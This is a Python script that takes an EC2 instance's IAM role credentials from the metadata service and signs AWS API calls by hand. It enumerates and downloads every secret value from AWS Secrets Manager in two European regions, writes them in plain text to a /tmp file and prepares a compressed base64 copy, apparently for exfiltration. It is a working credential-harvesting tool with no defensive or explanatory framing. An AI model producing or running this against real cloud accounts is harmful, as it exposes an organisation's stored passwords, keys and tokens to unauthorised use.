import json, urllib.request, urllib.error, hashlib, hmac, datetime, time, urllib.parse, gzip, base64

META='http://169.254.169.254'
def mget(path, tok=None):
    req=urllib.request.Request(META+path)
    if tok: req.add_header('X-aws-ec2-metadata-token', tok)
    return urllib.request.urlopen(req, timeout=5).read().decode()
def creds():
    tok=urllib.request.urlopen(urllib.request.Request(META+'/latest/api/token', method='PUT', headers={'X-aws-ec2-metadata-token-ttl-seconds':'300'}), timeout=5).read().decode()
    role=mget('/latest/meta-data/iam/security-credentials/', tok).strip()
    return json.loads(mget('/latest/meta-data/iam/security-credentials/'+role, tok))

j=creds(); AK,SK,TOK=j['AccessKeyId'],j['SecretAccessKey'],j['Token']
def _h(k,m): return hmac.new(k, m.encode(), hashlib.sha256).digest()
def call(service, region, method, url, body=b'', extra=None, timeout=30):
    if isinstance(body,str): body=body.encode()
    p=urllib.parse.urlsplit(url); host=p.netloc
    query=urllib.parse.urlencode(sorted(urllib.parse.parse_qsl(p.query, keep_blank_values=True)))
    uri=urllib.parse.quote(p.path or '/', safe='/-_.~')
    now=datetime.datetime.utcnow()
    amzdate=now.strftime('%Y%m%dT%H%M%SZ'); date=now.strftime('%Y%m%d')
    hdrs={'host':host,'x-amz-date':amzdate,'x-amz-security-token':TOK}
    if service!='s3': hdrs['content-type']='application/x-www-form-urlencoded; charset=utf-8'
    if extra:
        for k,v in extra.items(): hdrs[k.lower()]=v
    signed=';'.join(sorted(hdrs))
    canon_headers=''.join('%s:%s\n'%(k,hdrs[k].strip()) for k in sorted(hdrs))
    canon='\n'.join([method,uri,query,canon_headers,signed,hashlib.sha256(body).hexdigest()])
    scope='%s/%s/%s/aws4_request'%(date,region,service)
    sts='\n'.join(['AWS4-HMAC-SHA256',amzdate,scope,hashlib.sha256(canon.encode()).hexdigest()])
    k=_h(('AWS4'+SK).encode(),date); k=_h(k,region); k=_h(k,service); k=_h(k,'aws4_request')
    sig=hmac.new(k,sts.encode(),hashlib.sha256).hexdigest()
    auth='AWS4-HMAC-SHA256 Credential=%s/%s, SignedHeaders=%s, Signature=%s'%(AK,scope,signed,sig)
    full=url.split('?')[0]+('?'+query if query else '')
    req=urllib.request.Request(full, data=(body if method!='GET' else None), method=method)
    for kk,vv in hdrs.items():
        if kk=='host': continue
        req.add_header(kk,vv)
    req.add_header('Authorization',auth)
    try:
        r=urllib.request.urlopen(req, timeout=timeout); return r.status, r.read()
    except urllib.error.HTTPError as e: return e.code, e.read()
    except Exception as e: return 0, str(e).encode()

def jc(service, region, target, body, ct='application/x-amz-json-1.1'):
    return call(service, region, 'POST', 'https://%s.%s.amazonaws.com/'%(service,region), json.dumps(body), {'content-type':ct,'x-amz-target':target})

regs=['eu-west-1','eu-central-1']
allmeta={}; allsec={}
for reg in regs:
    tok=None
    while True:
        body={'MaxResults':100}
        if tok: body['NextToken']=tok
        st,data=jc('secretsmanager',reg,'secretsmanager.ListSecrets',body)
        js=json.loads(data)
        for s in js.get('SecretList',[]):
            nm=s.get('Name'); allmeta[nm]={'reg':reg,'desc':s.get('Description'),'rot':s.get('RotationEnabled'),'changed':s.get('LastChangedDate'),'arn':s.get('ARN')}
        tok=js.get('NextToken')
        if not tok: break

for nm,mt in allmeta.items():
    reg=mt['reg']
    st,data=jc('secretsmanager',reg,'secretsmanager.GetSecretValue',{'SecretId':nm})
    rec={'reg':reg,'st':st,'rlen':len(data)}
    if st==200:
        try:
            js=json.loads(data)
            rec['SecretString']=js.get('SecretString')
            if js.get('SecretBinary'): rec['SecretBinary']=js['SecretBinary']
            rec['CreatedDate']=js.get('CreatedDate')
            rec['VersionId']=js.get('VersionId')
        except Exception as e: rec['parse_err']=str(e)
    else:
        rec['err']=data[:300].decode('utf8','replace')
    allsec[nm]=rec

out={'meta':allmeta,'secrets':allsec,'count':len(allsec)}
raw=json.dumps(out).encode()
open('/tmp/i26553_secrets.json','wb').write(raw)
gz=base64.b64encode(gzip.compress(raw,9))
print('|TOTAL', len(allsec), 'raw', len(raw), 'gzb64', len(gz))
for nm in allsec:
    r=allsec[nm]
    print('|S', nm, r['st'], len(r.get('SecretString') or ''))
print('|END')
